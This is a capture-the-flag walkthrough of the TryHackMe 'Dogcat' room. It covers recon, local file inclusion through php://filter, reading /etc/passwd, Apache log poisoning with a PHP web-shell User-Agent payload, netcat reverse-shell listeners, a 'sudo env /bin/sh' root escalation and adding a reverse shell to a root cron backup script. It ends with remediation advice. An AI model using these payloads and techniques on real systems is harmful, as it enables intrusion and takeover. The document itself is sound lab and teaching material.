# Dogcat — TryHackMe Walkthrough

A walkthrough of the **Dogcat** room on TryHackMe, covering network reconnaissance, web directory enumeration, exploitation of a local file inclusion (LFI) vulnerability using PHP stream wrappers, and Apache access-log poisoning to achieve remote code execution. The walkthrough then demonstrates obtaining a web-server shell, using a permissive `sudo` rule for `env` to escalate to root, and identifying a scheduled backup script that can be modified to establish a second root shell and retrieve the final flag.

> **Disclaimer:** This write-up is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, callback addresses, payloads, credentials, and recovered flags are lab-specific and must not be reused elsewhere.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Dogcat |
| Difficulty | Easy |
| Operating System | Linux (service fingerprint indicates Ubuntu/Debian-based components; exact target release unconfirmed) |
| Machine Type | Boot2Root |
| Primary Services | SSH (22), HTTP (80) |
| Web Application | PHP-based Dogcat site |
| Main Vulnerabilities | Local file inclusion, PHP wrapper abuse, Apache log poisoning, permissive sudo rule for `env`, writable/controllable backup script workflow |
| Initial Access | LFI → Apache log poisoning → PHP command execution |
| Web Context | `www-data` |
| Privilege Escalation | `sudo env /bin/sh`; scheduled backup script abuse |
| Final Access | Root |

## Scope

The assessment covers the externally exposed SSH and HTTP services, the PHP application's file-inclusion behavior, and local privilege-escalation opportunities after obtaining a web-server shell. The documented attack path uses PHP stream wrappers to inspect application content, abuses Apache access logs as a PHP execution source, and then examines sudo permissions and scheduled backup tasks to reach root.

## Objectives

- Enumerate exposed ports and identify running services.
- Discover web application paths and available PHP pages.
- Identify and validate the LFI behavior.
- Use a PHP wrapper to read and decode application source or flag content.
- Identify the Apache access log and test log poisoning in the lab.
- Obtain command execution and a reverse shell as the web-server user.
- Retrieve the first flag and enumerate local privilege settings.
- Abuse the permitted `env` command through sudo to obtain root and retrieve the next flags.
- Inspect `/opt` and identify the scheduled backup script.
- Modify the backup workflow to obtain a further root shell and retrieve the final flag.

## Skills & Tools

`Nmap` · `Gobuster` · `Burp Suite` · `PHP` · `PHP Wrappers` · `LFI` · `Apache Log Poisoning` · `Netcat` · `sudo` · `GTFOBins` · `Cron` · `Bash`

## Attack Path

```text
Network reconnaissance
        |
        v
HTTP service and web directory enumeration
        |
        v
Identify PHP local file inclusion
        |
        v
Use PHP wrapper to inspect/decode content
        |
        v
Locate Apache access log
        |
        v
Poison User-Agent entry with PHP code
        |
        v
Trigger log inclusion through LFI
        |
        v
Remote command execution and reverse shell
        |
        v
Initial access as www-data
        |
        v
Abuse sudo permission for env
        |
        v
Root shell and flags 2/3
        |
        v
Inspect /opt/backups and backup.sh
        |
        v
Modify scheduled backup script
        |
        v
Second root reverse shell and flag 4
```

## Walkthrough

### 1. Network Reconnaissance

Start with an Nmap scan to identify open ports, service versions, and default scripts. The report's scan identifies SSH on port `22` and HTTP on port `80`.

**Nmap command:**

```bash
nmap -sC -sV -p- <TARGET_IP>
```

![Dogcat evidence 01](assets/dogcat-step-01.png)

### 2. Web Directory Enumeration

Enumerate the web server to discover hidden directories and application endpoints. The report uses Gobuster with a directory wordlist and identifies paths including `/cats/`, `/dogs/`, and `/server-status`.

**Gobuster command:**

```bash
gobuster dir -u http://<TARGET_IP>/ -w <WORDLIST_PATH> -x php,html,txt
```

![Dogcat evidence 02](assets/dogcat-step-02.png)

Review the discovered pages and identify how the application selects and includes the cat or dog content.

![Dogcat evidence 03](assets/dogcat-step-03.png)

### 3. Identify and Exploit Local File Inclusion

The application uses a PHP file-inclusion mechanism to load content based on a request parameter. The report demonstrates that the input can be manipulated to access files outside the intended content directory.

A PHP `php://filter` wrapper can be used to read a file and return its contents encoded as Base64. This is useful when the application includes PHP files and direct source disclosure would otherwise be difficult.

**Example wrapper pattern** (replace the parameter and file path with the values confirmed in the lab request):

```text
php://filter/convert.base64-encode/resource=<FILE_PATH>
```

Use the response body as Base64 input and decode it locally:

```bash
echo '<BASE64_OUTPUT>' | base64 -d
```

The report uses this approach to inspect the PHP source and locate the first flag. The screenshots on page 2 show the LFI request, the returned encoded content, and its decoded output.

![Dogcat evidence 04](assets/dogcat-step-04.png)

![Dogcat evidence 05](assets/dogcat-step-05.png)

### 4. Inspect the Application Source

The report then inspects the application's index page and decodes another Base64-encoded section. The recovered PHP source shows how the application handles the selected content and exposes the vulnerable inclusion behavior.

Use the source disclosure to understand the parameter and extension handling rather than guessing request values.

![Dogcat evidence 06](assets/dogcat-step-06.png)

![Dogcat evidence 07](assets/dogcat-step-07.png)

### 5. Bypass the Extension Restriction and Read Local Files

The report demonstrates adding an additional parameter to bypass the application's extension restriction. It then requests `/etc/passwd` to confirm that local file disclosure is possible.

**Validation target:**

```text
/etc/passwd
```

Keep the exact query parameter and request structure from the evidence when reproducing the lab; the report's screenshots contain the request details.

![Dogcat evidence 08](assets/dogcat-step-08.png)

### 6. Apache Access-Log Poisoning

To move from file disclosure to code execution, the report follows an Apache log-poisoning technique. First, use the LFI behavior to identify and include the Apache access log. The screenshots show the access-log content being returned through the vulnerable application.

A common lab test is to place a PHP expression in the HTTP `User-Agent` header, which Apache records in the access log. When the log is subsequently included by the vulnerable PHP page, the PHP code may be interpreted by the server.

**Illustrative User-Agent payload:**

```php
<?php system($_GET['cmd']); ?>
```

The exact request parameter and URL-encoding must match the LFI endpoint in the target. Only use this technique in the authorized lab.

![Dogcat evidence 09](assets/dogcat-step-09.png)

### 7. Trigger Command Execution and Prepare a Reverse Shell

After confirming that the access log can be included, the report places PHP code in the `User-Agent` header and uses the vulnerable inclusion path to execute a command. The screenshots on page 5 show the poisoned request and the reverse-shell stage.

Start a Netcat listener on the attacking machine:

```bash
nc -nvlp 1234
```

Configure the PHP reverse-shell payload with the reachable IP address of your TryHackMe VPN interface and the same listener port. The callback IP shown in the original report is session-specific; replace it with your own `<ATTACKER_IP>`.

**Reverse-shell callback settings:**

```text
ATTACKER_IP=<ATTACKER_IP>
ATTACKER_PORT=1234
```

![Dogcat evidence 10](assets/dogcat-step-10.png)

![Dogcat evidence 11](assets/dogcat-step-11.png)

When the poisoned log entry is included and executed, the listener should receive a connection. Verify the account context:

```bash
whoami
```

The report shows the initial shell running as `www-data`.

![Dogcat evidence 12](assets/dogcat-step-12.png)

### 8. Enumerate Sudo Permissions

From the initial shell, inspect the commands the current user is allowed to execute with elevated privileges:

```bash
sudo -l
```

The report identifies a passwordless sudo rule permitting `env` to run as root. This configuration is unsafe because `env` can be used to launch another program, including a shell, with the elevated execution context.

![Dogcat evidence 13](assets/dogcat-step-13.png)

### 9. Privilege Escalation Through `env`

Use the permitted command to start a shell with root privileges:

```bash
sudo env /bin/sh
```

Verify the resulting identity:

```bash
whoami
```

The report shows the command returning `root`. It then retrieves the second and third flags from the web and root directories.

```bash
cd /var/www
ls -la
cat <FLAG_2_FILE>
```

```bash
cd /root
ls -la
cat <FLAG_3_FILE>
```

Use the exact flag filenames shown by the target's directory listing; do not assume they are named identically on other systems.

![Dogcat evidence 14](assets/dogcat-step-14.png)

![Dogcat evidence 15](assets/dogcat-step-15.png)

### 10. Inspect the Backup Directory

The report continues by inspecting `/opt` and locating a `backups` directory containing `backup.sh` and a backup archive. Review the script to understand what it executes and how it is scheduled.

**Example enumeration commands:**

```bash
cd /opt
ls -la
cd backups
ls -la
cat backup.sh
```

The screenshot shows that the backup script archives `/root/container` into a backup file. The report then modifies the script so that it also initiates a reverse-shell connection.

![Dogcat evidence 16](assets/dogcat-step-16.png)

### 11. Modify the Backup Script and Obtain the Final Root Shell

The report adds a reverse-shell command to `backup.sh`, using port `4444`. Start a listener on the attacking machine:

```bash
nc -nvlp 4444
```

The callback address must be your current reachable VPN interface address:

```text
<ATTACKER_IP>:4444
```

After the scheduled backup script runs, the listener receives another shell. Verify root access and locate the final flag:

```bash
whoami
ls -la
cat flag4.txt
```

The final screenshot on page 7 shows the callback shell running as root and the fourth flag being read.

![Dogcat evidence 17](assets/dogcat-step-17.png)

![Dogcat evidence 18](assets/dogcat-step-18.png)

![Dogcat evidence 19](assets/dogcat-step-19.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Local file inclusion in the PHP application | High | Allows access to files outside the intended application content |
| PHP wrapper abuse | High | Can disclose PHP source or sensitive file contents in encoded form |
| Apache access-log poisoning combined with LFI | Critical | Can turn file inclusion into server-side command execution |
| Passwordless sudo permission for `env` | Critical | Allows the web-server account to launch a root shell |
| Privileged backup script workflow exposed to modification | Critical | Allows attacker-controlled commands to execute in a root scheduled task |

## Remediation Recommendations

- Replace user-controlled file inclusion with a strict allowlist of known content identifiers and fixed server-side file paths.
- Canonicalize and validate resolved paths; reject traversal sequences and stream-wrapper schemes such as `php://`.
- Disable unnecessary PHP stream-wrapper functionality where feasible and avoid including user-controlled files.
- Ensure Apache access logs are never included or interpreted as PHP source code.
- Store logs outside web-accessible locations and apply restrictive permissions.
- Remove the `sudo` permission for `env`; avoid granting web-server accounts any unnecessary sudo privileges.
- Ensure backup scripts and their parent directories are owned by root and are not writable by unprivileged users.
- Avoid executing scripts from locations writable by web-service accounts.
- Review cron and backup task permissions regularly and monitor modifications to privileged scripts.
- Rotate credentials and review sensitive files after suspected compromise.

## References

- [TryHackMe — Dogcat](https://tryhackme.com/room/dogcat)
- [PHP Documentation — Wrappers](https://www.php.net/manual/en/wrappers.php)
- [OWASP — Path Traversal](https://owasp.org/www-community/attacks/Path_Traversal)
- [Hacking Articles — Apache Log Poisoning through LFI](https://www.hackingarticles.in/apache-log-poisoning-through-lfi/)
- [GTFOBins — env](https://gtfobins.github.io/gtfobins/env/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)

---

*All 19 screenshots are embedded directly in this README using standard Markdown image syntax. The evidence images are stored in `assets/` and follow their order in the original DOCX. Commands are provided as copyable code blocks where the report supports an accurate transcription.*
